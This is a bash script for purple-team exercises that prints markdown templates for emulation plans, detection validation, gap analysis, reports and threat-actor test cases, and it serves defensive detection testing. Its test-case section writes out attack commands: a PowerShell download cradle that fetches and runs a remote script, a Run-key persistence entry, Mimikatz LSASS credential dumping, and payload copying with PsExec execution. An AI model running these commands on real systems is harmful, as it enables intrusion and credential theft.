#!/bin/bash
# Purple Team Operations Toolkit
# Usage: purple.sh <command> [options]

set -e

show_help() {
    cat << 'EOF'
Purple Team Operations Toolkit

Commands:
  emulate       Plan adversary emulation exercise
  validate      Validate detection coverage
  gap-analysis  Analyze detection gaps
  report        Generate purple team report
  test-cases    Create test cases from TTPs

Examples:
  purple.sh emulate --technique T1055 --scope endpoint
  purple.sh validate --rule "Process Injection"
  purple.sh gap-analysis --attack-chain "execution,persistence"
  purple.sh report --exercise EX-2024-001
  purple.sh test-cases --actor APT29
EOF
}

plan_emulation() {
    local technique="" scope="full"
    while [[ $# -gt 0 ]]; do
        case $1 in
            --technique) technique="$2"; shift 2 ;;
            --scope) scope="$2"; shift 2 ;;
            *) shift ;;
        esac
    done

    [[ -z "$technique" ]] && technique="T1055"

    cat << EOF
═══════════════════════════════════════════════════════════════
ADVERSARY EMULATION PLAN
Technique: $technique
Scope: $scope
═══════════════════════════════════════════════════════════════

## Emulation Exercise Plan

### Exercise Details
| Field | Value |
|-------|-------|
| Technique ID | $technique |
| Technique Name | [Lookup from ATT&CK] |
| Tactic | [Parent tactic] |
| Exercise Date | $(date +%Y-%m-%d) |
| Lead | |
| Scope | $scope |

### Pre-Exercise Checklist

- [ ] Stakeholders notified
- [ ] Test systems identified
- [ ] Detection rules documented
- [ ] Baseline established
- [ ] Rollback plan prepared
- [ ] Legal/compliance approval

## Atomic Red Team Tests

### Available Tests for $technique
\`\`\`bash
# List available atomics
Invoke-AtomicTest $technique -ShowDetailsBrief

# Get full details
Invoke-AtomicTest $technique -ShowDetails
\`\`\`

### Execution Commands
\`\`\`powershell
# Run all tests for technique
Invoke-AtomicTest $technique

# Run specific test number
Invoke-AtomicTest $technique -TestNumbers 1

# Run with cleanup
Invoke-AtomicTest $technique -Cleanup

# Run without prompt
Invoke-AtomicTest $technique -Confirm:\$false
\`\`\`

### Example: Process Injection (T1055)

#### T1055.001 - DLL Injection
\`\`\`powershell
# Atomic test
Invoke-AtomicTest T1055.001

# Manual test
\$targetPID = (Get-Process notepad).Id
\$dllPath = "C:\\test\\test.dll"
# Use injector tool
\`\`\`

#### T1055.012 - Process Hollowing
\`\`\`powershell
Invoke-AtomicTest T1055.012
\`\`\`

## MITRE Caldera Emulation

### Create Adversary Profile
\`\`\`yaml
adversary:
  name: Purple_Test_$technique
  description: Purple team test for $technique
  atomic_ordering:
    - $technique
  objective: detection_validation
\`\`\`

### Run Operation
\`\`\`bash
# Via Caldera API
curl -X POST "http://caldera:8888/api/v2/operations" \\
  -H "KEY: CALDERA_API_KEY" \\
  -d '{
    "name": "Purple_$technique",
    "adversary": {"adversary_id": "purple_test"},
    "planner": {"id": "atomic"},
    "source": {"id": "basic"}
  }'
\`\`\`

## Manual Emulation Procedures

### Execution Checklist
1. [ ] Document exact commands to run
2. [ ] Identify target system(s)
3. [ ] Set observation window (SIEM, EDR)
4. [ ] Execute technique
5. [ ] Capture artifacts
6. [ ] Document results
7. [ ] Clean up

### Observation Points
| Source | What to Monitor |
|--------|-----------------|
| SIEM | Relevant log events |
| EDR | Process/file/network events |
| Endpoint | Local logs, artifacts |
| Network | Traffic captures |

## Expected Detections

| Detection | Source | Rule Name | Expected Result |
|-----------|--------|-----------|-----------------|
| | SIEM | | Alert/No Alert |
| | EDR | | Alert/No Alert |
| | IDS | | Alert/No Alert |

## Post-Exercise

### Results Documentation
| Test | Detection Fired | Alert Time | Notes |
|------|-----------------|------------|-------|
| | Yes/No | | |

### Artifacts Collected
- [ ] SIEM alerts/logs
- [ ] EDR telemetry
- [ ] PCAP (if applicable)
- [ ] Endpoint artifacts

EOF
}

validate_detection() {
    local rule="" test_type="atomic"
    while [[ $# -gt 0 ]]; do
        case $1 in
            --rule) rule="$2"; shift 2 ;;
            --test) test_type="$2"; shift 2 ;;
            *) shift ;;
        esac
    done

    cat << EOF
═══════════════════════════════════════════════════════════════
DETECTION VALIDATION
Rule: ${rule:-general}
Test Type: $test_type
═══════════════════════════════════════════════════════════════

## Detection Rule Details

### Rule Information
| Field | Value |
|-------|-------|
| Rule Name | ${rule:-[Enter rule name]} |
| Detection Source | SIEM/EDR/IDS |
| MITRE Technique | |
| Rule Logic | |
| Expected Alert | |

## Validation Procedure

### Step 1: Baseline
\`\`\`bash
# Query current alerts (should be 0)
# Splunk
index=alerts rule_name="${rule:-*}" | stats count

# Elastic
GET alerts/_search { "query": { "match": { "rule.name": "${rule:-*}" }}}
\`\`\`

### Step 2: Execute Test

#### Using Atomic Red Team
\`\`\`powershell
# Find relevant atomic
\$technique = "TXXXX"  # Mapped technique
Invoke-AtomicTest \$technique -ShowDetails

# Execute
Invoke-AtomicTest \$technique -TestNumbers 1
\`\`\`

#### Manual Test
\`\`\`bash
# Document exact commands
# Example: Process injection test
# Command: [exact command]
# Expected behavior: [what should happen]
\`\`\`

### Step 3: Observe
- [ ] Check SIEM for alert (wait 5-15 min)
- [ ] Check EDR console
- [ ] Check email/Slack for notification
- [ ] Document alert contents

### Step 4: Validate Alert Quality

| Criterion | Pass/Fail | Notes |
|-----------|-----------|-------|
| Alert fired | | |
| Correct severity | | |
| Useful context | | |
| Actionable info | | |
| Low false positives | | |

### Step 5: Cleanup
\`\`\`powershell
# Atomic cleanup
Invoke-AtomicTest \$technique -Cleanup

# Manual cleanup
# [Cleanup commands]
\`\`\`

## Results Matrix

| Test Case | Expected | Actual | Gap |
|-----------|----------|--------|-----|
| Test 1 | Alert | Alert/No Alert | Yes/No |
| Test 2 | Alert | Alert/No Alert | Yes/No |

## Detection Tuning Recommendations

### If No Alert
- [ ] Check log ingestion
- [ ] Verify rule syntax
- [ ] Adjust thresholds
- [ ] Add missing data sources

### If Too Many Alerts (FP)
- [ ] Add exclusions
- [ ] Narrow scope
- [ ] Adjust logic

### Recommended Changes
| Change | Justification | Priority |
|--------|---------------|----------|
| | | |

EOF
}

analyze_gaps() {
    local attack_chain=""
    while [[ $# -gt 0 ]]; do
        case $1 in
            --attack-chain) attack_chain="$2"; shift 2 ;;
            *) shift ;;
        esac
    done

    cat << EOF
═══════════════════════════════════════════════════════════════
DETECTION GAP ANALYSIS
Attack Chain: ${attack_chain:-full-lifecycle}
═══════════════════════════════════════════════════════════════

## Coverage Assessment by Tactic

### Initial Access (TA0001)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1566 | .001 Spear Phishing Attachment | | None/Partial/Full | |
| T1566 | .002 Spear Phishing Link | | | |
| T1190 | Exploit Public-Facing App | | | |
| T1078 | Valid Accounts | | | |

### Execution (TA0002)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1059 | .001 PowerShell | | | |
| T1059 | .003 Windows Command Shell | | | |
| T1059 | .005 Visual Basic | | | |
| T1204 | User Execution | | | |

### Persistence (TA0003)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1547 | .001 Registry Run Keys | | | |
| T1053 | .005 Scheduled Task | | | |
| T1543 | .003 Windows Service | | | |

### Privilege Escalation (TA0004)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1055 | Process Injection | | | |
| T1134 | Access Token Manipulation | | | |

### Defense Evasion (TA0005)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1070 | .001 Clear Event Logs | | | |
| T1036 | Masquerading | | | |
| T1027 | Obfuscated Files | | | |

### Credential Access (TA0006)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1003 | .001 LSASS Memory | | | |
| T1003 | .002 SAM | | | |
| T1110 | Brute Force | | | |

### Discovery (TA0007)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1082 | System Information Discovery | | | |
| T1083 | File and Directory Discovery | | | |
| T1018 | Remote System Discovery | | | |

### Lateral Movement (TA0008)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1021 | .001 RDP | | | |
| T1021 | .002 SMB/Admin Shares | | | |
| T1021 | .006 WinRM | | | |

### Exfiltration (TA0010)
| Technique | Sub-Technique | Detection Rule | Coverage | Test Result |
|-----------|---------------|----------------|----------|-------------|
| T1041 | Exfil Over C2 | | | |
| T1567 | Exfil to Cloud | | | |

## Gap Summary

### Coverage Statistics
| Tactic | Total Techniques | Covered | Partial | None |
|--------|------------------|---------|---------|------|
| Initial Access | | | | |
| Execution | | | | |
| Persistence | | | | |
| Priv Esc | | | | |
| Defense Evasion | | | | |
| Cred Access | | | | |
| Discovery | | | | |
| Lateral Movement | | | | |
| Exfiltration | | | | |

### Critical Gaps (Prioritize)
| Technique | Why Critical | Effort to Close |
|-----------|--------------|-----------------|
| | High-use by adversaries | |
| | No visibility | |

### Remediation Plan
| Gap | Required Data | Detection Rule | Owner | ETA |
|-----|---------------|----------------|-------|-----|
| | | | | |

## ATT&CK Navigator Export

\`\`\`json
{
  "name": "Detection Coverage - $(date +%Y%m%d)",
  "domain": "enterprise-attack",
  "techniques": [
    {"techniqueID": "T1566.001", "color": "#00ff00", "comment": "Full coverage"},
    {"techniqueID": "T1055", "color": "#ffff00", "comment": "Partial"},
    {"techniqueID": "T1003.001", "color": "#ff0000", "comment": "No coverage"}
  ],
  "legendItems": [
    {"label": "Full Coverage", "color": "#00ff00"},
    {"label": "Partial Coverage", "color": "#ffff00"},
    {"label": "No Coverage", "color": "#ff0000"}
  ]
}
\`\`\`

EOF
}

generate_report() {
    local exercise=""
    while [[ $# -gt 0 ]]; do
        case $1 in
            --exercise) exercise="$2"; shift 2 ;;
            *) shift ;;
        esac
    done

    [[ -z "$exercise" ]] && exercise="EX-$(date +%Y%m%d)"

    cat << EOF
═══════════════════════════════════════════════════════════════
PURPLE TEAM EXERCISE REPORT
Exercise: $exercise
Date: $(date +%Y-%m-%d)
═══════════════════════════════════════════════════════════════

# Purple Team Exercise Report

## Executive Summary

**Exercise ID:** $exercise
**Date:** $(date +%Y-%m-%d)
**Duration:** [X hours]
**Participants:** [Red/Blue team members]

### Key Findings
- ✅ [Detection that worked]
- ❌ [Gap identified]
- ⚠️ [Partial detection]

### Overall Assessment
[Summary paragraph]

---

## Exercise Objectives

1. Validate detection for [specific techniques]
2. Test response procedures for [scenario]
3. Identify gaps in [area]

## Scope

### In Scope
- Systems: 
- Techniques: 
- Time window: 

### Out of Scope
- 

---

## Attack Narrative

### Timeline

| Time | Action | Technique | Detection |
|------|--------|-----------|-----------|
| 09:00 | Exercise start | N/A | N/A |
| 09:15 | Initial access via... | T1XXX | Yes/No |
| 09:30 | Established persistence | T1XXX | Yes/No |
| | | | |
| XX:XX | Exercise end | N/A | N/A |

### Attack Path

\`\`\`
[Initial Access] ──▶ [Execution] ──▶ [Persistence] ──▶ [Priv Esc] ──▶ [Objective]
    T1566.001          T1059.001       T1547.001         T1055          T1041
      ✅                  ✅              ❌               ⚠️             ✅
\`\`\`

---

## Detection Results

### Detections That Fired

| Detection | Source | Time to Alert | Quality |
|-----------|--------|---------------|---------|
| | SIEM/EDR | X min | Good/Fair/Poor |

### Expected Detections That Did NOT Fire

| Detection | Technique | Root Cause | Remediation |
|-----------|-----------|------------|-------------|
| | | Missing log source | Enable logging |
| | | Rule too narrow | Tune rule |

---

## Findings

### Finding 1: [Title]
- **Severity:** Critical/High/Medium/Low
- **Technique:** T1XXX
- **Description:** 
- **Evidence:** 
- **Remediation:** 
- **Owner:** 
- **Due Date:** 

### Finding 2: [Title]
...

---

## Metrics

| Metric | Value | Target | Status |
|--------|-------|--------|--------|
| Techniques Tested | X | | |
| Detection Rate | X% | >80% | 🟢/🟡/🔴 |
| Avg Time to Detect | X min | <15 min | 🟢/🟡/🔴 |
| Gaps Identified | X | | |

---

## Recommendations

### Immediate (0-7 days)
1. [ ] 
2. [ ] 

### Short-term (7-30 days)
1. [ ] 
2. [ ] 

### Long-term (30-90 days)
1. [ ] 

---

## Appendices

### A. Detailed Test Results
[Attach detailed logs]

### B. Detection Rules Tested
[List of rules]

### C. Artifacts Collected
[Evidence inventory]

---

**Prepared by:** [Purple Team Lead]
**Reviewed by:** [SOC Manager]

EOF
}

create_test_cases() {
    local actor=""
    while [[ $# -gt 0 ]]; do
        case $1 in
            --actor) actor="$2"; shift 2 ;;
            *) shift ;;
        esac
    done

    [[ -z "$actor" ]] && actor="Generic APT"

    cat << EOF
═══════════════════════════════════════════════════════════════
TEST CASES FROM THREAT ACTOR: $actor
═══════════════════════════════════════════════════════════════

## Threat Actor Overview

| Attribute | Value |
|-----------|-------|
| Actor Name | $actor |
| Motivation | |
| Targets | |
| Active Since | |

## TTP-Based Test Cases

### TC-001: Initial Access - Spear Phishing
**Technique:** T1566.001
**Actor Usage:** $actor commonly uses spear phishing with malicious attachments

**Test Steps:**
1. Create test phishing email with Office doc
2. Send to test user
3. User opens attachment
4. Macro executes

**Expected Detection:**
- Email gateway blocks/quarantines
- Endpoint detects macro execution
- SIEM alert for suspicious Office process spawn

**Atomic Test:**
\`\`\`powershell
Invoke-AtomicTest T1566.001
\`\`\`

---

### TC-002: Execution - PowerShell
**Technique:** T1059.001
**Actor Usage:** $actor uses encoded PowerShell for execution

**Test Steps:**
1. Execute encoded PowerShell command
2. Download remote script
3. Execute in memory

**Test Command:**
\`\`\`powershell
# Encoded command
powershell -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0...

# Download cradle
IEX (New-Object Net.WebClient).DownloadString('http://test/script.ps1')
\`\`\`

**Expected Detection:**
- PowerShell script block logging
- Encoded command detection
- Network connection to suspicious domain

---

### TC-003: Persistence - Registry Run Key
**Technique:** T1547.001
**Actor Usage:** $actor establishes persistence via Run keys

**Test Steps:**
1. Add registry key to HKCU Run
2. Verify execution on login

**Test Command:**
\`\`\`powershell
# Atomic test
Invoke-AtomicTest T1547.001

# Manual
Set-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name "Test" -Value "C:\\test\\malware.exe"
\`\`\`

**Expected Detection:**
- Registry modification alert
- New Run key created

---

### TC-004: Credential Access - LSASS Memory
**Technique:** T1003.001
**Actor Usage:** $actor dumps credentials from LSASS

**Test Steps:**
1. Execute Mimikatz or equivalent
2. Attempt to access LSASS memory

**Test Command:**
\`\`\`powershell
# Atomic test
Invoke-AtomicTest T1003.001

# Manual (with Mimikatz)
privilege::debug
sekurlsa::logonpasswords
\`\`\`

**Expected Detection:**
- EDR blocks LSASS access
- Alert on credential dumping tool
- Sysmon event for LSASS access

---

### TC-005: Lateral Movement - Admin Shares
**Technique:** T1021.002
**Actor Usage:** $actor uses admin shares for lateral movement

**Test Steps:**
1. Authenticate to remote system
2. Copy payload to ADMIN$ or C$
3. Execute via service/scheduled task

**Test Command:**
\`\`\`cmd
# Copy to admin share
copy payload.exe \\\\target\\c$\\windows\\temp\\

# Execute via PsExec
psexec \\\\target -s cmd.exe
\`\`\`

**Expected Detection:**
- Admin share access logged
- Remote service creation
- PsExec signature

---

## Test Execution Matrix

| Test ID | Technique | Validated | Detection | Notes |
|---------|-----------|-----------|-----------|-------|
| TC-001 | T1566.001 | [ ] | | |
| TC-002 | T1059.001 | [ ] | | |
| TC-003 | T1547.001 | [ ] | | |
| TC-004 | T1003.001 | [ ] | | |
| TC-005 | T1021.002 | [ ] | | |

## Resources

- ATT&CK Navigator: https://mitre-attack.github.io/attack-navigator/
- Atomic Red Team: https://github.com/redcanaryco/atomic-red-team
- MITRE Caldera: https://caldera.mitre.org

EOF
}

case "${1:-}" in
    emulate) shift; plan_emulation "$@" ;;
    validate) shift; validate_detection "$@" ;;
    gap-analysis) shift; analyze_gaps "$@" ;;
    report) shift; generate_report "$@" ;;
    test-cases) shift; create_test_cases "$@" ;;
    -h|--help|help|"") show_help ;;
    *) echo "Unknown command: $1"; show_help; exit 1 ;;
esac
